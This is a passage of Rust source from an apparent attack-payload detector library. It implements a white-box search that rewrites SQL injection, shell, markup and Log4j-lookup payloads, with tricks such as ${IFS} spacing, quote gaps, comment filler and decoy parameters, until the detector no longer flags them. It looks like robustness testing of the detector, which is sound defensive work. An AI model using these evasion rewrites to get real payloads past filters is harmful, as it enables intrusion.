                .take_while(|byte| byte.is_ascii_alphanumeric() || **byte == b'_')
                .count();
            let assignment = name > 0
                && !bytes[0].is_ascii_digit()
                && (bytes.get(name) == Some(&b'=')
                    || (bytes.get(name) == Some(&b'+') && bytes.get(name + 1) == Some(&b'=')));
            let redirection =
                (0..bytes.len()).any(|at| plain(at) && matches!(bytes[at], b'<' | b'>'));
            let operator = [&b">"[..], b"<", b">&", b"<&", b">|"]
                .iter()
                .any(|operator| bytes.ends_with(operator));
            let dollar = bytes.last() == Some(&b'$') && plain(bytes.len() - 1);
            let comment = states[range.start] == Shell::Comment;
            match &bytes[..] {
                b"[[" => in_test = true,
                b"]]" => in_test = false,
                _ => {}
            }
            ShellWord {
                range,
                reserved,
                assignment,
                redirection,
                operator,
                dollar,
                comment,
                in_test,
            }
        })
        .collect()
}

/// Returns the spaces that a shell splits words on, each with whether
/// `${IFS}` can replace it as well as a tab. Spaces in quotes, comments,
/// variables, and arithmetic are left out. Only a tab replaces a space
/// next to a reserved word, an assignment, a redirection or its target, a
/// comment, or a bare `$`, or inside `[[ ... ]]`, where `${IFS}` would join
/// the words around it into one that means something else.
fn shell_separators(units: &[Unit], states: &[Shell]) -> Vec<(usize, bool)> {
    let words = shell_word_info(units, states);
    let variables = shell_variables(units);
    let arithmetic = shell_arithmetic(units, states);
    let mut separators = Vec::new();
    let mut next = 0;
    for at in 0..units.len() {
        while next < words.len() && words[next].range.start <= at {
            next += 1;
        }
        if !(units[at].is_space() && states[at] == Shell::Plain) || variables[at] {
            continue;
        }
        let before = next.checked_sub(1).map(|index| &words[index]);
        let target = next
            .checked_sub(2)
            .is_some_and(|index| words[index].operator);
        let after = words.get(next);
        let joins = |word: Option<&ShellWord>| {
            word.is_some_and(|word| word.reserved || word.assignment || word.redirection)
        };
        let tab_only = arithmetic[at]
            || target
            || joins(before)
            || joins(after)
            || before.is_some_and(|word| word.dollar || word.in_test)
            || after.is_some_and(|word| word.comment);
        separators.push((at, !tab_only));
    }
    separators
}

/// Returns the characters before which a quote can go: between two raw
/// letters of an unquoted word that is not an assignment, a reserved word,
/// the name of a variable, an arithmetic expression, or the user name of a
/// tilde prefix such as `~root`.
fn shell_quote_gaps(units: &[Unit], states: &[Shell]) -> Vec<usize> {
    let variables = shell_variables(units);
    let arithmetic = shell_arithmetic(units, states);
    let mut gaps = Vec::new();
    for word in shell_word_info(units, states) {
        if word.reserved
            || word.assignment
            || units[word.range.clone()]
                .iter()
                .any(|unit| unit.byte == b'=')
        {
            continue;
        }
        let tilde = if units[word.range.start].byte == b'~' {
            (word.range.start..word.range.end)
                .find(|&at| units[at].byte == b'/')
                .unwrap_or(word.range.end)
        } else {
            word.range.start
        };
        gaps.extend(
            (tilde.max(word.range.start + 1)..word.range.end).filter(|&at| {
                [at - 1, at].iter().all(|&at| {
                    units[at].is_raw_letter()
                        && states[at] == Shell::Plain
                        && !variables[at]
                        && !arithmetic[at]
                })
            }),
        );
    }
    gaps
}

/// Returns the slashes of a path after which a segment can go: not those of
/// `://` or of a leading `//`.
fn path_slashes(value: &[u8]) -> Vec<usize> {
    let mut slashes = Vec::new();
    let mut at = 0;
    while at < value.len() {
        if value[at] != b'/' {
            at += 1;
            continue;
        }
        let end = value[at..]
            .iter()
            .position(|&byte| byte != b'/')
            .map_or(value.len(), |len| at + len);
        let scheme = at > 0 && value[at - 1] == b':';
        let leading = at == 0 && end - at >= 2;
        if !scheme && !leading {
            slashes.extend(at..end);
        }
        at = end;
    }
    slashes
}

/// How markup reads a character.
// Quoted and DeclarationQuoted hold an input-derived delimiter byte.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Markup {
    /// Outside any tag.
    Outside,
    /// Among the names of a tag, where a space separates attributes.
    Name,
    /// After `=` and before the value.
    Equals,
    /// In a value without quotes, which a space ends.
    Unquoted,
    /// In a value in these quotes.
    Quoted(u8),
    /// In a declaration or processing instruction, such as `<!ENTITY` or
    /// `<?xml`.
    Declaration,
    /// In a literal in these quotes in a declaration.
    DeclarationQuoted(u8),
    /// In the text of an element that holds no tags, such as `script`,
    /// up to its end tag.
    RawText,
}

/// The elements whose text HTML reads up to their end tag, without tags.
const RAW_TEXT: &[&[u8]] = &[
    b"script",
    b"style",
    b"textarea",
    b"title",
    b"xmp",
    b"iframe",
    b"noembed",
    b"noframes",
    b"plaintext",
];

/// Returns how markup reads each character of a payload, and how it reads
/// what follows the payload.
fn markup_states(units: &[Unit]) -> (Vec<Markup>, Markup) {
    let mut state = Markup::Outside;
    let mut states = Vec::with_capacity(units.len());
    // The name of the tag being read, in lowercase, whether it is an end
    // tag, and whether its name is still being read.
    let mut name: Vec<u8> = Vec::new();
    let mut end_tag = false;
    let mut naming = false;
    // The element whose raw text is being read.
    let mut raw: Vec<u8> = Vec::new();
    for (at, unit) in units.iter().enumerate() {
        let byte = unit.byte;
        let space = unit.is_whitespace();
        let next = units.get(at + 1).map(|unit| unit.byte);
        states.push(state);
        if naming && state == Markup::Name {
            if byte.is_ascii_alphanumeric() {
                name.push(byte.to_ascii_lowercase());
            } else if !(byte == b'/' && name.is_empty()) {
                naming = false;
            }
        }
        state = match state {
            Markup::RawText => {
                let closes = byte == b'<'
                    && next == Some(b'/')
                    && units.len() >= at + 2 + raw.len()
                    && units[at + 2..at + 2 + raw.len()]
                        .iter()
                        .zip(&raw)
                        .all(|(unit, &byte)| unit.byte.to_ascii_lowercase() == byte)
                    && units.get(at + 2 + raw.len()).is_none_or(|unit| {
                        unit.is_whitespace() || matches!(unit.byte, b'/' | b'>')
                    });
                if closes {
                    name.clear();
                    end_tag = true;
                    naming = true;
                    Markup::Name
                } else {
                    state
                }
            }
            Markup::Outside if byte == b'<' => match next {
                Some(next) if next.is_ascii_alphabetic() || next == b'/' => {
                    name.clear();
                    end_tag = next == b'/';
                    naming = true;
                    Markup::Name
                }
                Some(b'!' | b'?') => Markup::Declaration,
                _ => Markup::Outside,
            },
            Markup::Outside => Markup::Outside,
            Markup::Quoted(quote) if byte == quote => Markup::Name,
            Markup::Quoted(_) => state,
            Markup::DeclarationQuoted(quote) if byte == quote => Markup::Declaration,
            Markup::DeclarationQuoted(_) => state,
            Markup::Declaration if byte == b'>' => Markup::Outside,
            _ if byte == b'>' => {
                naming = false;
                if !end_tag && RAW_TEXT.contains(&&name[..]) {
                    raw.clone_from(&name);
                    Markup::RawText
                } else {
                    Markup::Outside
                }
            }
            Markup::Declaration if matches!(byte, b'"' | b'\'') => Markup::DeclarationQuoted(byte),
            Markup::Declaration => state,
            Markup::Name | Markup::Equals if matches!(byte, b'"' | b'\'') => Markup::Quoted(byte),
            Markup::Name if byte == b'=' => Markup::Equals,
            Markup::Name => state,
            Markup::Equals if space => state,
            Markup::Equals | Markup::Unquoted if !space => Markup::Unquoted,
            Markup::Equals | Markup::Unquoted => Markup::Name,
        };
    }
    (states, state)
}

/// Returns whether `input` is XML rather than HTML, so that names keep
/// their case and only XML whitespace separates them.
fn is_xml(input: &[u8]) -> bool {
    [&b"<?xml"[..], b"<!doctype", b"<!entity"]
        .iter()
        .any(|marker| {
            input
                .windows(marker.len())
                .any(|window| window.eq_ignore_ascii_case(marker))
        })
}

/// Returns the spaces that separate the names of a tag before a name, and
/// the spaces between the words of a declaration.
fn markup_separators(units: &[Unit], states: &[Markup]) -> Vec<usize> {
    (1..units.len().saturating_sub(1))
        .filter(|&at| {
            let next = units[at + 1];
            units[at].is_space()
                && match states[at] {
                    Markup::Name => next.byte.is_ascii_alphabetic(),
                    Markup::Declaration => !next.is_whitespace() && !units[at - 1].is_whitespace(),
                    _ => false,
                }
        })
        .collect()
}

/// Returns where text can go around a payload: before it, unless it is a
/// URL with a scheme such as `javascript:`, and after it, unless it ends in
/// a tag, a script, a style, or a template expression. A payload with
/// neither a tag nor a template delimiter takes no text, and neither does
/// an XML document.
fn text_places(value: &[u8], units: &[Unit]) -> (bool, bool) {
    // An XML document has no text before its prolog or after its root.
    if is_xml(value) {
        return (false, false);
    }
    let (states, end) = markup_states(units);
    let tag = states.contains(&Markup::Name) || states.contains(&Markup::Declaration);
    let decoded: Vec<u8> = units
        .iter()
        .map(|unit| unit.byte.to_ascii_lowercase())
        .collect();
    let template = [&b"{{"[..], b"{%", b"${", b"#{", b"<%"]
        .iter()
        .any(|delimiter| contains(&decoded, delimiter));
    if !tag && !template {
        return (false, false);
    }
    let start = decoded
        .iter()
        .position(|&byte| byte > b' ')
        .unwrap_or(decoded.len());
    let scheme_len = decoded[start..]
        .iter()
        .position(|&byte| !(byte.is_ascii_alphanumeric() || b"+.-".contains(&byte)))
        .unwrap_or(decoded.len() - start);
    let url = scheme_len > 0
        && decoded[start].is_ascii_alphabetic()
        && decoded.get(start + scheme_len) == Some(&b':');
    if url {
        return (false, false);
    }
    let unclosed = |open: &[u8], close: &[u8]| {
        let last = |needle: &[u8]| {
            decoded
                .windows(needle.len())
                .rposition(|window| window == needle)
        };
        last(open) > last(close)
    };
    let count = |byte: u8| decoded.iter().filter(|&&b| b == byte).count();
    let after = end == Markup::Outside
        && !unclosed(b"<script", b"</script")
        && !unclosed(b"<style", b"</style")
        && count(b'{') == count(b'}')
        && !unclosed(b"<%", b"%>")
        && !value.is_empty();
    (true, after)
}

/// Returns whether `${` at `at` opens a lookup of Log4j, such as
/// `${jndi:...}`, `${env:PATH}`, `${${lower:j}...}`, or `${hostName}`,
/// which reads a space as part of its name.
fn is_lookup(input: &[u8], at: usize) -> bool {
    let rest = &input[at + 2..];
    let name = rest
        .iter()
        .position(|&byte| !(byte.is_ascii_alphanumeric() || b"_.-".contains(&byte)))
        .unwrap_or(rest.len());
    matches!(rest.get(name), Some(b':' | b'}' | b'$'))
}

/// Returns where a space may go in a template expression: after an opening
/// delimiter, or before a closing one, without splitting either, without
/// separating whitespace control such as `{%-` or `-}}` from its
/// delimiter, and outside the lookups of Log4j.
fn template_gaps(input: &[u8]) -> Vec<usize> {
    // The `{` that each `}` closes.
    let mut opens = Vec::new();
    let mut opener = vec![None; input.len()];
    for (at, &byte) in input.iter().enumerate() {
        match byte {
            b'{' => opens.push(at),
            b'}' => opener[at] = opens.pop(),
            _ => {}
        }
    }
    let single = |open: usize| {
        open > 0
            && matches!(input[open - 1], b'$' | b'#')
            && input.get(open + 1) != Some(&b'{')
            && !(input[open - 1] == b'$' && is_lookup(input, open - 1))
    };
    (1..=input.len())
        .filter(|&at| {
            let rest = &input[at..];
            let next = rest.first().copied();
            let opened = at >= 2
                && match &input[at - 2..at] {
                    b"{{" | b"{%" | b"#{" => true,
                    b"${" => !is_lookup(input, at - 2),
                    _ => false,
                }
                && !matches!(
                    next,
                    Some(
                        b'-' | b'+'
                            | b'~'
                            | b'{'
                            | b'%'
                            | b'#'
                            | b'}'
                            | b'/'
                            | b'>'
                            | b'!'
                            | b'^'
                            | b'&'
                            | b'='
                    )
                );
            let joined = matches!(input[at - 1], b'}' | b'%' | b'{' | b'-' | b'+' | b'~');
            let closing = !joined
                && (rest.starts_with(b"}}")
                    || rest.starts_with(b"%}")
                    || (next == Some(b'}') && opener[at].is_some_and(single)));
            opened || closing
        })
        .collect()
}

/// Returns the length of the CR LF at `at`, raw or percent-encoded in
/// either case.
fn line_end(input: &[u8], at: usize) -> Option<usize> {
    let rest = &input[at..];
    if rest.starts_with(b"\r\n") {
        Some(2)
    } else if rest.len() >= 6 && rest[..6].eq_ignore_ascii_case(b"%0d%0a") {
        Some(6)
    } else {
        None
    }
}

/// Returns where the name of the parameter that carries a payload begins
/// and where its value begins: `Some(0)` and 3 for `id=1 OR 1=1`,
/// `Some(10)` and 13 for `/products?id=10`, and `None` and 0 for a payload
/// without a name.
fn parameter_name(payload: &[u8]) -> (Option<usize>, usize) {
    let end = payload
        .iter()
        .position(|&byte| !(byte.is_ascii_alphanumeric() || b"_./?&-[]".contains(&byte)))
        .unwrap_or(payload.len());
    if payload.get(end) != Some(&b'=') {
        return (None, 0);
    }
    let start = payload[..end]
        .iter()
        .rposition(|&byte| byte == b'?' || byte == b'&')
        .map_or(0, |at| at + 1);
    match payload.get(start) {
        Some(&byte) if start < end && (byte.is_ascii_alphabetic() || byte == b'_') => {
            (Some(start), end + 1)
        }
        _ => (None, 0),
    }
}

/// An input that a search considers: the payload, which rewrites change,
/// and the parameters around it.
#[derive(Clone, PartialEq, Eq)]
struct Candidate {
    bytes: Vec<u8>,
    /// The value of the payload, after the name of its parameter.
    value: Range<usize>,
    /// Where the name of the parameter of the payload begins, before which
    /// parameters can go.
    name: Option<usize>,
}

impl fmt::Debug for Candidate {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("Candidate")
            .field("len", &self.bytes.len())
            .field("value", &self.value)
            .field("name", &self.name)
            .finish()
    }
}

impl Candidate {
    fn new(payload: &[u8]) -> Self {
        let (name, value) = parameter_name(payload);
        Self {
            bytes: payload.to_vec(),
            value: value..payload.len(),
            name,
        }
    }

    /// Returns this candidate with `with` inserted at `at`, which is before
    /// the value or after it.
    fn around(&self, at: usize, with: &[u8]) -> Self {
        let mut candidate = Self {
            bytes: splice(&self.bytes, at, 0, with),
            ..self.clone()
        };
        // An empty value at the end stays before what is appended.
        if at < self.value.start {
            candidate.value = self.value.start + with.len()..self.value.end + with.len();
        }
        candidate
    }

    /// Applies `rewrite` at a place that `rng` chooses.
    fn rewrite(
        &self,
        rewrite: Rewrite,
        rng: &mut Rng,
        words: &[Vec<u8>],
        parameters: &[Vec<u8>],
    ) -> Option<Self> {
        if rewrite == Rewrite::Context {
            let parameter = pick(rng, parameters, |parameter| !parameter.contains(&b'&'))?;
            return Some(match self.name {
                Some(name) if rng.below(2) == 0 => self.around(name, &[parameter, b"&"].concat()),
                _ => self.around(self.bytes.len(), &[&b"&"[..], parameter].concat()),
            });
        }
        let value = rewrite.apply(&self.bytes[self.value.clone()], rng, words)?;
        let mut bytes = Vec::with_capacity(self.bytes.len() + value.len());
        bytes.extend_from_slice(&self.bytes[..self.value.start]);
        bytes.extend_from_slice(&value);
        bytes.extend_from_slice(&self.bytes[self.value.end..]);
        Some(Self {
            bytes,
            value: self.value.start..self.value.start + value.len(),
            name: self.name,
        })
    }
}

/// Words that [`Rewrite::SqlCommentText`], [`Rewrite::ShellCommentText`],
/// and [`Rewrite::Text`] add by default: ordinary prose and the text of
/// ordinary pages.
pub const DEFAULT_WORDS: &[&[u8]] = &[
    b"the",
    b"and",
    b"hello world",
    b"Lorem ipsum dolor sit amet",
    b"Thank you for your order",
    b"Please find attached the report",
    b"John Smith",
    b"New York NY 10001",
    b"Order 10234",
    b"blue ceramic mug",
    b"2026-11-29",
    b"user at example dot com",
    b"privacy policy",
    b"terms of service",
    b"sign in to continue",
    b"free shipping on orders over 50",
];

/// Parameters that [`Rewrite::Context`] adds by default: those of
/// ordinary query strings and forms.
pub const DEFAULT_PARAMETERS: &[&[u8]] = &[
    b"page=2",
    b"lang=en",
    b"sort=asc",
    b"id=42",
    b"q=blue+ceramic+mug",
    b"utm_source=newsletter",
    b"utm_medium=email",
    b"ref=homepage",
    b"view=grid",
    b"currency=EUR",
    b"session=7f3a9c2e41d8",
    b"theme=dark",
    b"name=John+Smith",
    b"email=user%40example.com",
    b"date=2026-11-29",
    b"per_page=50",
];

/// A deterministic generator of the choices of a search.
// Its state can reveal the caller's seed, so it has no Debug formatter.
#[derive(Clone)]
struct Rng(u64);

impl Rng {
    fn next(&mut self) -> u64 {
        // SplitMix64.
        self.0 = self.0.wrapping_add(0x9E37_79B9_7F4A_7C15);
        let mut z = self.0;
        z = (z ^ (z >> 30)).wrapping_mul(0xBF58_476D_1CE4_E5B9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94D0_49BB_1331_11EB);
        z ^ (z >> 31)
    }

    /// Returns a value below `bound`, which is not zero.
    fn below(&mut self, bound: usize) -> usize {
        // The remainder is below `bound`, which fits in `usize`.
        (self.next() % bound as u64) as usize
    }

    /// Returns one of `values`, chosen uniformly, or `None` when there is
    /// none.
    fn choice<'v, T>(&mut self, values: &'v [T]) -> Option<&'v T> {
        if values.is_empty() {
            None
        } else {
            values.get(self.below(values.len()))
        }
    }
}

/// The lowest output-layer value that the threshold of each category flags,
/// or `None` for a category that is never flagged.
type Boundaries = [Option<i64>; Category::COUNT];

/// Returns the boundaries of `thresholds`.
fn boundaries(thresholds: Thresholds) -> Boundaries {
    let mut boundaries = [None; Category::COUNT];
    for (category, threshold) in thresholds.iter() {
        boundaries[category.index()] = threshold.score().and_then(|score| {
            (-128..=127)
                .find(|&value| score_of_logit(value) >= score)
                .map(i64::from)
        });
    }
    boundaries
}

/// The value of an input without a window, which scores 0.
const NO_WINDOW: i64 = -128;

/// Returns the margin of `input` in `categories`: see [`Search::margin`].
fn margin(
    detector: &Detector,
    boundaries: &Boundaries,
    input: &[u8],
    categories: CategorySet,
) -> i64 {
    let mut rows = [(0, 0); Category::COUNT];
    let mut count = 0;
    for category in categories.iter() {
        if let Some(boundary) = boundaries[category.index()] {
            rows[count] = (category.index(), boundary);
            count += 1;
        }
    }
    let rows = &rows[..count];
    if rows.is_empty() {
        return i64::MIN;
    }
    let model = detector.scorer().model();
    let kernel = detector.scorer().kernel();
    let last = model.layer_count() - 1;
    let output = model.layer(last).expect("a model has an output layer");
    let mut highest = i64::MIN;
    let mut windows = false;
    for window in fingerprint::fingerprints(input) {
        windows = true;
        let trace = model.trace(kernel, &window);
        let accumulators = trace
            .accumulators(last)
            .expect("the trace has the output layer");
        for &(row, boundary) in rows {
            let value = (i64::from(accumulators[row]) * i64::from(output.multipliers()[row])
                + (1i64 << (output.shift() - 1)))
                >> output.shift();
            // Below the lowest value, every value scores the same.
            highest = highest.max(value.max(NO_WINDOW) - boundary);
        }
    }
    if !windows {
        for &(_, boundary) in rows {
            highest = highest.max(NO_WINDOW - boundary);
        }
    }
    highest
}

/// Returns the [equivalences](Rewrite::equivalences) of `categories`.
fn default_rewrites(categories: CategorySet) -> Vec<Rewrite> {
    let mut rewrites = Vec::new();
    for category in categories.iter() {
        for &rewrite in Rewrite::equivalences(category) {
            if !rewrites.contains(&rewrite) {
                rewrites.push(rewrite);
            }
        }
    }
    rewrites
}

/// A white-box search for a rewrite of a payload that a [`Detector`] does
/// not flag. See the [module documentation](self).
///
/// Each step draws [`candidates`](Self::candidates) rewrites of the best
/// input so far, each from a [rewrite](Self::rewrites) applied at a random
/// place, and keeps the one with the lowest [margin](Self::margin) when
/// that is lower than the margin of the best input. The search ends when
/// the [categories](Self::categories) are no longer flagged, or with
/// [`evade_all`](Self::evade_all) when no category is, when it evaluated
/// [`budget`](Self::budget) candidates, or after
/// [`patience`](Self::patience) steps without progress.
///
/// `Debug` reports configuration and the counts of words and parameters,
/// without their bytes, the detector, the field separator, or the seed.
#[derive(Clone)]
pub struct Search<'a> {
    detector: &'a Detector,
    categories: Option<CategorySet>,
    evade_all: bool,
    fields: Option<u8>,
    rewrites: Option<Vec<Rewrite>>,
    words: Vec<Vec<u8>>,
    parameters: Vec<Vec<u8>>,
    budget: usize,
    candidates: usize,
    patience: usize,
    growth: usize,
    seed: u64,
}

impl fmt::Debug for Search<'_> {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("Search")
            .field("categories", &self.categories)
            .field("evade_all", &self.evade_all)
            .field("split_fields", &self.fields.is_some())
            .field("rewrites", &self.rewrites)
            .field("word_count", &self.words.len())
            .field("parameter_count", &self.parameters.len())
            .field("budget", &self.budget)
            .field("candidates", &self.candidates)
            .field("patience", &self.patience)
            .field("growth", &self.growth)
            .finish()
    }
}

impl<'a> Search<'a> {
    /// Creates a search against `detector` that evades the categories that
    /// it flags in the payload with their
    /// [equivalences](Rewrite::equivalences), the
    /// [default words](DEFAULT_WORDS) and [parameters](DEFAULT_PARAMETERS),
    /// a budget of 2,000 evaluations, 16 candidates per step, a patience of
    /// 12 steps, growth of 512 bytes, and seed 0.
    #[must_use]
    pub fn new(detector: &'a Detector) -> Self {
        Self {
            detector,
            categories: None,
            evade_all: false,
            fields: None,
            rewrites: None,
            words: DEFAULT_WORDS.iter().map(|word| word.to_vec()).collect(),
            parameters: DEFAULT_PARAMETERS
                .iter()
                .map(|parameter| parameter.to_vec())
                .collect(),
            budget: 2000,
            candidates: 16,
            patience: 12,
            growth: 512,
            seed: 0,
        }
    }

    /// Sets the categories of the attack, which the search evades. By
    /// default they are the categories that the detector flags in the
    /// payload.
    #[must_use]
    pub fn categories(mut self, categories: impl Into<CategorySet>) -> Self {
        self.categories = Some(categories.into());
        self
    }

    /// Sets whether the search also evades every other category, so that
    /// it ends only when the detector flags nothing, as against a caller
    /// that acts on any flag. A rewrite can make a payload look malformed
    /// or like another attack, which a search of only the
    /// [categories](Self::categories) of the attack ignores. It is off by
    /// default.
    #[must_use]
    pub const fn evade_all(mut self, evade_all: bool) -> Self {
        self.evade_all = evade_all;
        self
    }

    /// Sets whether the detector scores the fields of each candidate that
    /// a separator divides it into apart, such as the parameters of a query
    /// string at each `&` with `Some(b'&')`, as [`Detector::detect_fields`]
    /// does, or the whole candidate with `None`, the default. A caller that
    /// scores each parameter apart gives [`Rewrite::Context`] nothing to
    /// dilute.
    #[must_use]
    pub const fn fields(mut self, separator: Option<u8>) -> Self {
        self.fields = separator;
        self
    }

    /// Sets the rewrites to apply. By default they are the
    /// [equivalences](Rewrite::equivalences) of the
    /// [categories](Self::categories). Those of several categories can
    /// change a payload of one of them for the interpreter of the other, so
    /// set the rewrites that keep the payload an attack of each.
    #[must_use]
    pub fn rewrites(mut self, rewrites: &[Rewrite]) -> Self {
        self.rewrites = Some(rewrites.to_vec());
        self
    }

    /// Sets the words that the rewrites of [`Rewrite::dilutions`] add. A
    /// rewrite skips a word that its interpreter would not ignore, such as
    /// one with `*/` in an SQL comment.
    #[must_use]
    pub fn words<I>(mut self, words: I) -> Self
    where
        I: IntoIterator,
        I::Item: AsRef<[u8]>,
    {
        self.words = words
            .into_iter()
            .map(|word| word.as_ref().to_vec())
            .collect();
        self
    }

    /// Sets the parameters that [`Rewrite::Context`] adds. A parameter
    /// with `&` is skipped.
    #[must_use]
    pub fn parameters<I>(mut self, parameters: I) -> Self
    where
        I: IntoIterator,
        I::Item: AsRef<[u8]>,
    {
        self.parameters = parameters
            .into_iter()
            .map(|parameter| parameter.as_ref().to_vec())
            .collect();
        self
    }

    /// Sets the most candidates that the search evaluates.
    #[must_use]
    pub const fn budget(mut self, evaluations: usize) -> Self {
        self.budget = evaluations;
        self
    }

    /// Sets how many candidates each step draws, at least 1.
    #[must_use]
    pub const fn candidates(mut self, candidates: usize) -> Self {
        self.candidates = if candidates == 0 { 1 } else { candidates };
        self
    }

    /// Sets how many steps without progress end the search, at least 1.
    #[must_use]
    pub const fn patience(mut self, steps: usize) -> Self {
        self.patience = if steps == 0 { 1 } else { steps };
        self
    }

    /// Sets how many bytes longer than the payload a candidate may be.
    #[must_use]
    pub const fn growth(mut self, bytes: usize) -> Self {
        self.growth = bytes;
        self
    }

    /// Sets the seed of the choices, so that other runs explore other
    /// rewrites. The same seed and settings give the same outcome.
    #[must_use]
    pub const fn seed(mut self, seed: u64) -> Self {
        self.seed = seed;
        self
    }

    /// Returns the margin of `input` in `categories`, in units of 1/16 of
    /// a logit: the highest, over the windows of `input` and the categories
    /// that the detector can flag, of the value of the output layer, less
    /// the lowest value that the threshold of the category flags. The value
    /// is not clamped above, so the margin falls while a score stays at
    /// 255, and is raised to -128, which scores 0, below. The detector flags one of `categories` in `input`
    /// exactly when the margin is at least 0. The margin is `i64::MIN` when
    /// the threshold of every one of `categories` is
    /// [`Threshold::NEVER`](crate::Threshold::NEVER). With
    /// [`fields`](Self::fields), it is the highest margin of any field.
    #[must_use]
    pub fn margin(&self, input: &[u8], categories: CategorySet) -> i64 {
        let boundaries = boundaries(self.detector.thresholds());
        self.margin_with(&boundaries, input, categories)
    }

    /// Returns the margin of `input` in `categories` with `boundaries`, of
    /// each field with [`fields`](Self::fields).
    fn margin_with(&self, boundaries: &Boundaries, input: &[u8], categories: CategorySet) -> i64 {
        match self.fields {
            Some(separator) => input
                .split(|&byte| byte == separator)
                .map(|field| margin(self.detector, boundaries, field, categories))
                .max()
                .unwrap_or(i64::MIN),
            None => margin(self.detector, boundaries, input, categories),
        }
    }

    /// Returns the detection of `input`, of each field with
    /// [`fields`](Self::fields).
    fn detect(&self, input: &[u8]) -> Detection {
        match self.fields {
            Some(separator) => self
                .detector
                .detect_fields(input.split(|&byte| byte == separator)),
            None => self.detector.detect(input),
        }
    }

    /// Runs the search from `payload`.
    #[must_use]
    pub fn run(&self, payload: &[u8]) -> Outcome {
        let initial = self.detect(payload);
        let categories = self.categories.unwrap_or(initial.flagged());
        let objective = if self.evade_all {
            CategorySet::ALL
        } else {
            categories
        };
        let rewrites = self
            .rewrites
            .clone()
            .unwrap_or_else(|| default_rewrites(categories));
        let boundaries = boundaries(self.detector.thresholds());
        let initial_margin = self.margin_with(&boundaries, payload, objective);
        let flagged =
            |detection: &Detection| !detection.flagged().intersection(objective).is_empty();
        let mut best = Candidate::new(payload);
        let mut best_margin = initial_margin;
        let mut detection = initial;
        let mut rng = Rng(self.seed ^ 0x5EA2_C4E5_7E57_0001);
        let mut evaluations = 0;
        let mut applied = Vec::new();
        let mut idle = 0;
        let limit = payload.len().saturating_add(self.growth);
        while flagged(&detection)
            && evaluations < self.budget
            && idle < self.patience
            && !rewrites.is_empty()
        {
            let mut step: Option<(Candidate, i64, Rewrite)> = None;
            for _ in 0..self.candidates {
                if evaluations >= self.budget {
                    break;
                }
                let rewrite = rewrites[rng.below(rewrites.len())];
                let Some(candidate) =
                    best.rewrite(rewrite, &mut rng, &self.words, &self.parameters)
                else {
                    continue;
                };
                if candidate.bytes.len() > limit {
                    continue;
                }
                evaluations += 1;
                let candidate_margin = self.margin_with(&boundaries, &candidate.bytes, objective);
                if step
                    .as_ref()
                    .is_none_or(|(_, margin, _)| candidate_margin < *margin)
                {
                    step = Some((candidate, candidate_margin, rewrite));
                }
            }
            match step {
                Some((candidate, candidate_margin, rewrite)) if candidate_margin < best_margin => {
                    best = candidate;
                    best_margin = candidate_margin;
                    detection = self.detect(&best.bytes);
                    applied.push(rewrite);
                    idle = 0;
                }
                _ => idle += 1,
            }
        }
        Outcome {
            input: best.bytes,
            categories,
            initial,
            detection,
            initial_margin,
            margin: best_margin,
            evaluations,
            rewrites: applied,
        }
    }
}

/// The result of a [`Search`].
///
/// `Debug` shows the length, the decisions, and the names of the rewrites,
/// and no input bytes.
#[derive(Clone, PartialEq, Eq)]
pub struct Outcome {
    input: Vec<u8>,
    categories: CategorySet,
    initial: Detection,
    detection: Detection,
    initial_margin: i64,
    margin: i64,
    evaluations: usize,
    rewrites: Vec<Rewrite>,
}

impl Outcome {
    /// Returns the best rewrite of the payload that the search found: the
    /// payload itself when no rewrite lowered its margin.
    #[must_use]
    pub fn input(&self) -> &[u8] {
        &self.input
    }

    /// Returns the best rewrite of the payload.
    #[must_use]
    pub fn into_input(self) -> Vec<u8> {
        self.input
    }

    /// Returns the categories of the attack, which the search tried to
    /// evade.
    #[must_use]
    pub const fn categories(&self) -> CategorySet {
        self.categories
    }

    /// Returns the detection of the payload, of each field with
    /// [`Search::fields`].
    #[must_use]
    pub const fn initial(&self) -> Detection {
        self.initial
    }

    /// Returns the detection of the best rewrite, of each field with
    /// [`Search::fields`].
    #[must_use]
    pub const fn detection(&self) -> Detection {
        self.detection
    }

    /// Returns the scores of the best rewrite.
    #[must_use]
    pub const fn scores(&self) -> Scores {
        self.detection.scores()
    }

    /// Returns whether the detector flags one of the
    /// [categories](Self::categories) in the payload and none of them in
    /// the best rewrite. It is false for a payload that none of them was
    /// flagged in, which had nothing to evade. The best rewrite can still be
    /// flagged in another category: see [`unflagged`](Self::unflagged).
    #[must_use]
    pub const fn evaded(&self) -> bool {
        !self
            .initial
            .flagged()
            .intersection(self.categories)
            .is_empty()
            && self
                .detection
                .flagged()
                .intersection(self.categories)
                .is_empty()
    }

    /// Returns whether the detector flags no category at all in the best
    /// rewrite, which a caller that acts on any flag lets through. It is
    /// true for a payload that was not flagged to begin with.
    #[must_use]
    pub const fn unflagged(&self) -> bool {
        !self.detection.is_flagged()
    }

    /// Returns the [margin](Search::margin) of the payload in the
    /// categories that the search lowered: every category with
    /// [`Search::evade_all`], otherwise the [categories](Self::categories).
    #[must_use]
    pub const fn initial_margin(&self) -> i64 {
        self.initial_margin
    }

    /// Returns the margin of the best rewrite in the same categories as
    /// [`initial_margin`](Self::initial_margin), which is at most that of
    /// the payload.
    #[must_use]
    pub const fn margin(&self) -> i64 {
        self.margin
    }

    /// Returns how many candidates the search evaluated.
    #[must_use]
    pub const fn evaluations(&self) -> usize {
        self.evaluations
    }

    /// Returns the rewrites that turned the payload into the best rewrite,
    /// in the order they were applied.
    #[must_use]
    pub fn rewrites(&self) -> &[Rewrite] {
        &self.rewrites
    }
}

/// Shows the length, the decisions, and the names of the rewrites, and no
/// input bytes.
impl fmt::Debug for Outcome {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("Outcome")
            .field("len", &self.input.len())
            .field("categories", &self.categories)
            .field("initial", &self.initial)
            .field("detection", &self.detection)
            .field("initial_margin", &self.initial_margin)
            .field("margin", &self.margin)
            .field("evaluations", &self.evaluations)
            .field("rewrites", &self.rewrites)
            .finish()
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::{Scorer, Threshold, Thresholds};

    fn words() -> Vec<Vec<u8>> {
        vec![b"filler".to_vec(), b"bad */ word".to_vec(), b"<b>".to_vec()]
    }

    /// Returns every distinct output of `rewrite` on `input` in 256 tries.
